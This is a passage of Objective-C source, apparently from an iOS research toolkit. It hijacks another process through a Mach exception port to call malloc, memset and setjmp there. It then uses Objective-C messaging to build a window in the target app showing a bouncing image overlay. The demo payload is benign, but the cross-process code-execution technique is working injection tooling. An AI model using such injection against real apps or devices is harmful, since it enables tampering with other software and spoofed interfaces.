    uint64_t buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x400}, 1, 8000);
    NSLog(@"[rc] demo: remote buf=%#llx", buf);
    if (!buf) goto out;
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x400}, 3, 8000);
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * RC_SPILL_BYTES;
        if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * RC_SPILL_BYTES, chunk);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + (uint64_t)i * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }

    uint64_t app = rc_msg(&s, appCls, "sharedApplication", 0, 0, 0, 0, 0);
    uint64_t wins = rc_msg(&s, app, "windows", 0, 0, 0, 0, 0);
    uint64_t host = rc_msg(&s, wins, "firstObject", 0, 0, 0, 0, 0);
    uint64_t scene = host ? rc_msg(&s, host, "windowScene", 0, 0, 0, 0, 0) : 0;
    NSLog(@"[rc] demo: app=%#llx windows=%#llx host=%#llx scene=%#llx", app,
          wins, host, scene);
    if (!scene) goto out;
    uint64_t win = rc_msg(&s, winCls, "alloc", 0, 0, 0, 0, 0);
    win = rc_msg(&s, win, "initWithWindowScene:", 1, scene, 0, 0, 0);
    if (!win) goto out;
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000, 0}, 2, 8000);
    rc_msg(&s, win, "setWindowLevel:", 0, 0, 0, 0, 0);
    rc_msg(&s, win, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);
    NSLog(@"[rc] demo: phase 1 done, restoring for run-loop checkin");
    rc_session_stop(&s, 8000);
    usleep(RC_PHASE_PAUSE_US);
    if (!rc_session_resume(&s)) goto out;
    if (progress) progress(2);

    // ---- phase 2: image view ----
    uint64_t pathStr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              buf, 0, 0, 0);
    uint64_t img = pathStr ?
        rc_msg(&s, imgCls, "imageWithContentsOfFile:", 1, pathStr, 0, 0, 0) : 0;
    if (!img) {
        // Sandbox could not read the bundle: fall back to an SF Symbol so the
        // demo still proves the chain end to end.
        uint64_t sfName = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                                 buf + offStar, 0, 0, 0);
        uint64_t symCfg = 0;
        if (cfgCls) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){100, 0}, 2, 8000);
            symCfg = rc_msg(&s, cfgCls, "configurationWithPointSize:", 0,
                            0, 0, 0, 0);
        }
        img = symCfg ?
            rc_msg(&s, imgCls, "systemImageNamed:withConfiguration:", 2,
                   sfName, symCfg, 0, 0) :
            rc_msg(&s, imgCls, "systemImageNamed:", 1, sfName, 0, 0, 0);
    }
    NSLog(@"[rc] demo: path=%#llx img=%#llx", pathStr, img);
    if (!img) goto out;
    // The bundled PNG is 200x200 pixels: load it as a 2x image so the view
    // is 100x100 points and the sprite is crisp on a 2x display.
    if (imgCls) {
        uint64_t cg = rc_msg(&s, img, "CGImage", 0, 0, 0, 0, 0);
        if (cg) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){2, 0}, 2, 8000);
            uint64_t scaled = rc_msg(&s, imgCls,
                "imageWithCGImage:scale:orientation:", 2, cg, 0, 0, 0);
            NSLog(@"[rc] demo: cg=%#llx scaled=%#llx", cg, scaled);
            if (scaled) img = scaled;
        }
    }
    uint64_t iv = rc_msg(&s, ivCls, "alloc", 0, 0, 0, 0, 0);
    iv = rc_msg(&s, iv, "initWithImage:", 1, img, 0, 0, 0);
    if (!iv) goto out;
    rc_msg(&s, win, "addSubview:", 1, iv, 0, 0, 0);
    uint64_t layer = rc_msg(&s, iv, "layer", 0, 0, 0, 0, 0);
    uint64_t keyX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyX, 0, 0, 0);
    uint64_t keyY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyY, 0, 0, 0);
    uint64_t animX = keyX ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyX, 0, 0, 0) : 0;
    uint64_t n50 = rc_msg(&s, numCls, "numberWithInt:", 1, 50, 0, 0, 0);
    if (animX && n50) rc_msg(&s, animX, "setFromValue:", 1, n50, 0, 0, 0);
    CGFloat width = UIScreen.mainScreen.bounds.size.width;
    CGFloat height = UIScreen.mainScreen.bounds.size.height;
    int endX = (int)lrint(width - 50.0);
    int endY = (int)lrint(height - 50.0);
    if (endX <= 50 || endY <= 50) goto out;
    uint64_t n325 = rc_msg(&s, numCls, "numberWithInt:", 1, endX, 0, 0, 0);
    NSLog(@"[rc] demo: phase 2 done, restoring for run-loop checkin");
    rc_session_stop(&s, 8000);
    usleep(RC_PHASE_PAUSE_US);
    if (!rc_session_resume(&s)) goto out;
    if (progress) progress(3);

    // ---- phase 3: configure, add, and reveal both bounces in one commit ----
    if (animX && n325) rc_msg(&s, animX, "setToValue:", 1, n325, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurX}, 1, 8000);
    if (animX) rc_msg(&s, animX, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animX) rc_msg(&s, animX, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animX) rc_msg(&s, animX, "setAutoreverses:", 1, 1, 0, 0, 0);
    uint64_t timing = 0;
    if (timingCls && linearName) {
        timing = rc_msg(&s, timingCls, "functionWithName:", 1, linearName,
                        0, 0, 0);
    }
    if (animX && timing) {
        rc_msg(&s, animX, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBX, 0, 0, 0);
    // The horizontal animation is added in this final phase, in the same
    // transaction that makes the window visible.  An animation committed
    // while the window is still hidden is dropped by the target's repeated
    // run-loop restores (device-observed: a hidden-commit X animation never
    // ran, while the Y animation added together with setHidden: did).
    uint64_t animY = keyY ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyY, 0, 0, 0) : 0;
    if (animY && n50) rc_msg(&s, animY, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n617 = rc_msg(&s, numCls, "numberWithInt:", 1, endY, 0, 0, 0);
    if (animY && n617) rc_msg(&s, animY, "setToValue:", 1, n617, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurY}, 1, 8000);
    if (animY) rc_msg(&s, animY, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animY) rc_msg(&s, animY, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animY) rc_msg(&s, animY, "setAutoreverses:", 1, 1, 0, 0, 0);
    if (animY && timing) {
        rc_msg(&s, animY, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBY, 0, 0, 0);
    if (layer && animX && keyBX) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animX, keyBX, 0, 0);
    }
    if (layer && animY && keyBY) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animY, keyBY, 0, 0);
    }
    rc_msg(&s, win, "setHidden:", 1, 0, 0, 0, 0);
    ok = 1;
    NSLog(@"[rc] demo: overlay installed win=%#llx iv=%#llx", win, iv);

out:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    NSLog(@"[rc] demo done ok=%d", ok);
    return ok ? 0 : -1;
}
